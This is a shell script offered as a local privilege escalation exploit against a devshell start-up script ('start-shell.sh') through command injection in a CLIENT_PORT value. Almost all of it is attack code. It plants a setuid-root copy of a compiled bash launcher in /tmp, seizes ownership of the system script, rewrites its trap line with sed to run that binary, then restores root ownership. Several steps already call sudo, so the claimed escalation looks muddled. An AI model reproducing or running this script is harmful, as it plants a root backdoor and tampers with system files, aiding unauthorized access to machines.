# PortPaws - Local Privilege Escalation via OS Command Injection (CMi - CWE 78) & Script Modifying

# Echo the path 
echo "/google/devshell/start-shell.sh"

# Set the 'trap', LMAO
(                                                                                                                                            
  DEVSHELL_CLIENTS_DIR="/tmp"
  CLIENT_PORT="8080; id; whoami"
  trap "sudo rm -f ${DEVSHELL_CLIENTS_DIR}/${CLIENT_PORT}" EXIT
  exit
)

# Now for the fun part. (root). Known shell escapes suck, how about something else?

# Set up junk for later
printf '#include <stdio.h>\n#include <stdlib.h>\nint main() { \n\nsystem("/bin/bash --norc");\n return 0; }\n' > /tmp/8080.c

# Compile that for later (with extra shit that's important for later)
gcc -o /tmp/8080 /tmp/8080.c && chmod +x /tmp/8080 && sudo chown root:root /tmp/8080 && sudo chmod u+s /tmp/8080 

# Delete the C file
rm /tmp/8080.c

# Set /google/devshell/start-shell.sh to be owned by you, so you can edit
sudo chown $USER:$USER /google/devshell/start-shell.sh

# Edit the line you need
sudo sed -i 's|trap "sudo rm -f \${DEVSHELL_CLIENTS_DIR}/\${CLIENT_PORT}" \\|trap "sudo ${DEVSHELL_CLIENTS_DIR}/${CLIENT_PORT}" \\|' /google/devshell/start-shell.sh

# Give it back to (root) again
sudo chown root:root /google/devshell/start-shell.sh

# Run it
(                                                                                                                                            
  DEVSHELL_CLIENTS_DIR="/tmp"
  CLIENT_PORT="8080"
  trap "sudo ${DEVSHELL_CLIENTS_DIR}/${CLIENT_PORT}" EXIT
  exit
)

# Change the prompt (normal ones suck)
export PS1="Zoey@hacker: # "

# First written on a 2020 MacBook Air - Silver.
# I echo the path, because I'm tired of trying to find vulnerable paths for old bugs after months, LOL.
# I found the bug yesterday, and fixed/wrote the script today.
